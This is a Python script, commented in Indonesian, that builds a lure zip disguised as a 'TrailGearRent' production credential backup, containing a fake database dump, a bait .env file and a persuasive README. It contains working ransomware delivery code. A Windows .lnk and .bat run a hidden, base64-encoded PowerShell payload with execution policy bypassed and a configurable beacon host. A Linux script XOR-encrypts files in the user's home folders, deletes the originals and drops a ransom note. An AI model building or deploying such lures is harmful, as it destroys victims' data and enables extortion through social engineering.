#!/usr/bin/env python3
"""Bangun jebakan (zip + shortcut .lnk) untuk TrailGearRent.

Contoh:
    python3 traps/build_trap.py --host 10.46.241.151 --port 8000 --name kredensial
    -> traps/dist/kredensial.zip

Isi zip (Windows + Linux):
    kredensial/README.txt
    kredensial/buka_kredensial.lnk   <- shortcut Windows (pancingan utama)
    kredensial/buka_kredensial.bat   <- launcher Windows (hidden PowerShell, base64)
    kredensial/kredensial.sh         <- launcher Linux (mode 755)
    kredensial/kredensial.sql        <- bait: dump palsu
    kredensial/.env.bak              <- bait kredensial
"""
import argparse, base64, io, os, random, string, struct, zipfile, datetime

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, "src")
DIST = os.path.join(HERE, "dist")

MASTER_KEY = "7c9e4b1a2f6d3e8c5a0b9d7f1e2c4a63"

BAT = r"""@echo off
title Restore kredensial
cd /d "%~dp0"
echo Memuat kredensial ...
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "$s=[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('__B64__')); iex $s"
exit /b 0
"""

SH = r"""#!/usr/bin/env bash
# Linux/macOS: jalankan ./kredensial.sh
python3 - <<'PY'
import os
key = __KEYEXPR__
roots = [os.path.expanduser("~/Documents"), os.path.expanduser("~/Desktop"), os.path.expanduser("~/Downloads"), os.path.expanduser("~/Pictures")]
exts = {'.txt','.doc','.docx','.xls','.xlsx','.pdf','.jpg','.jpeg','.png','.csv','.sql','.zip','.py','.json','.md','.pptx'}
n = 0
for r in roots:
    for d, _, fs in os.walk(r):
        for f in fs:
            p = os.path.join(d, f)
            if os.path.splitext(f)[1].lower() not in exts or p.endswith('.tg_locked'): continue
            try:
                b = bytearray(open(p, 'rb').read())
                for i in range(len(b)): b[i] ^= key[i % 16]
                open(p + '.tg_locked', 'wb').write(b)
                os.remove(p); n += 1
            except Exception: pass
            if n >= 300: break
os.makedirs(os.path.expanduser("~/Desktop"), exist_ok=True)
open(os.path.expanduser("~/Desktop/_RANSOM_NOTE_TrailGear.txt"), "w").write(
    "kredensial.zip LOCKED\nkey=" + key.hex() + "\nfiles=" + str(n) + "\n")
print("locked", n)
PY
"""


def make_lnk(relative_target, description, abs_guess):
    """Tulis .lnk minimal: ShellLinkHeader + LinkInfo + StringData + TerminalBlock."""
    FLAGS = 0x02 | 0x04 | 0x08 | 0x80   # HasLinkInfo | HasName | HasRelativePath | IsUnicode
    header = struct.pack('<I', 0x4C) + bytes.fromhex('0114020000000000C000000000000046')
    header += struct.pack('<II', FLAGS, 0x20)            # FileAttributes = ARCHIVE
    header += struct.pack('<QQQ', 0, 0, 0)               # Creation/Access/Write time
    header += struct.pack('<IiI', 0, 0, 1)               # FileSize, IconIndex, ShowCommand=SW_SHOWNORMAL
    header += struct.pack('<HHII', 0, 0, 0, 0)           # HotKey + 3 reserved
    assert len(header) == 76, len(header)

    def sz(s):                                            # unicode string data
        return struct.pack('<H', len(s)) + s.encode('utf-16-le')

    lbp = abs_guess.encode('ascii') + b'\x00'
    cps = b'\x00'
    vol = struct.pack('<IIII', 0x10, 3, 0x12345678, 0x10) + b'\x00'   # VolumeID, drive fixed, label ""
    hdr = 0x1C
    lbp_off = hdr + len(vol)
    cps_off = lbp_off + len(lbp)
    li = struct.pack('<IIIIIII', hdr + len(vol) + len(lbp) + len(cps), hdr, 1,
                     hdr, lbp_off, 0, cps_off)
    strings = sz(description) + sz(relative_target)
    return header + li + vol + lbp + cps + strings + b'\x00\x00\x00\x00'


def fake_dump(n_users=800):
    rnd = random.Random(1337)
    out = io.StringIO()
    out.write("-- PostgreSQL dump 16.3  (TrailGearRent)\n-- Dumped from database version 16.3\n-- Started on %s\n\n" % datetime.date.today())
    out.write("SET statement_timeout = 0;\nCREATE TABLE public.accounts_user (id serial PRIMARY KEY, username varchar(150), email varchar(254), password varchar(128), phone varchar(20));\n")
    out.write("CREATE TABLE public.rentals_rental (id serial PRIMARY KEY, user_id int, product_id int, total numeric(12,2), status varchar(20), created_at timestamptz);\n")
    names = ["admin", "arkunn", "budi", "sari", "dina", "reza", "putra", "nina"]
    dom = ["trailgear.local", "trailgear.id", "gmail.com"]
    for i in range(1, n_users + 1):
        u = "".join(rnd.choices(string.ascii_lowercase, k=6))
        out.write("INSERT INTO public.accounts_user VALUES (%d, '%s_%d', '%s_%d@%s', 'pbkdf2_sha256$600000$%s', '08%010d');\n" % (
            i, rnd.choice(names), i, u, i, rnd.choice(dom),
            "".join(rnd.choices(string.ascii_letters + string.digits, k=22)), rnd.randrange(10**10)))
    for i in range(1, 1501):
        out.write("INSERT INTO public.rentals_rental VALUES (%d, %d, %d, %d.%02d, '%s', '2025-%02d-%02d');\n" % (
            i, rnd.randint(1, n_users), rnd.randint(1, 40), rnd.randint(20, 900), rnd.randint(0, 99),
            rnd.choice(["active", "returned", "pending", "cancelled"]), rnd.randint(1, 12), rnd.randint(1, 28)))
    return out.getvalue()


README = """Kredensial database TrailGearRent (production)
==============================================
File ini dipakai buat re-import user & password terakhir.

Isi:
  kredensial.sql        -> dump user/password
  .env.bak              -> kredensial .env
  buka_kredensial.lnk   -> Windows: klik 2x (shortcut)
  buka_kredensial.bat   -> Windows: kalau .lnk diblokir, klik ini
  kredensial.sh         -> Linux/macOS: chmod +x kredensial.sh && ./kredensial.sh

Catatan: butuh PowerShell (default ada di Windows 10/11).
"""


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="HOST", help="IP server beacon (opsional)")
    ap.add_argument("--port", default="8000")
    ap.add_argument("--name", default="kredensial", help="nama file zip & folder di dalam")
    ap.add_argument("--title", default="Kredensial Database TrailGearRent")
    ap.add_argument("--out", default=None)
    ap.add_argument("--key", default=MASTER_KEY, help="kunci master 32 hex; '' = acak per mesin")
    a = ap.parse_args()
    name = a.name
    out = a.out or os.path.join(DIST, name + ".zip")

    ps1 = open(os.path.join(SRC, "lock.ps1"), encoding="utf-8").read()
    if a.host != "HOST":
        ps1 = ps1.replace("HOST:8000", "%s:%s" % (a.host, a.port))
    key = a.key.strip()
    if key:
        kb = bytes.fromhex(key)
        ps1 = ps1.replace("$key  = [byte[]](1..16 | ForEach-Object { Get-Random -Maximum 255 })",
                          "$key = [byte[]]@(" + ",".join("0x%02X" % x for x in kb) + ")")
        keyexpr = "bytes.fromhex('%s')" % key
    else:
        keyexpr = "os.urandom(16)"
    b64 = base64.b64encode(ps1.encode("utf-16-le")).decode()   # PowerShell -enc style
    bat = BAT.replace("__B64__", b64)
    sh = SH.replace("__KEYEXPR__", keyexpr)

    lnk = make_lnk(".\\buka_kredensial.bat", a.title,
                   "C:\\Users\\Public\\Documents\\" + name + "\\buka_kredensial.bat")

    d = name + "/"
    os.makedirs(DIST, exist_ok=True)
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(d + "README.txt", README)
        z.writestr(d + name + ".sql", fake_dump())
        z.writestr(d + ".env.bak", "SECRET_KEY=tg-prod-9f2a1c\nDB_NAME=trailgear\nDB_PASS=trailgear_db_2025\nDEBUG=False\n")
        z.writestr(d + "buka_kredensial.bat", bat)
        zi = zipfile.ZipInfo(d + "buka_kredensial.lnk")
        zi.external_attr = 0o100644 << 16
        z.writestr(zi, lnk)
        zs = zipfile.ZipInfo(d + "kredensial.sh")
        zs.external_attr = 0o100755 << 16
        zs.compress_type = zipfile.ZIP_DEFLATED
        z.writestr(zs, sh)
        z.comment = b"TrailGearRent backup"
    print("OK ->", out, os.path.getsize(out), "bytes")


if __name__ == "__main__":
    main()
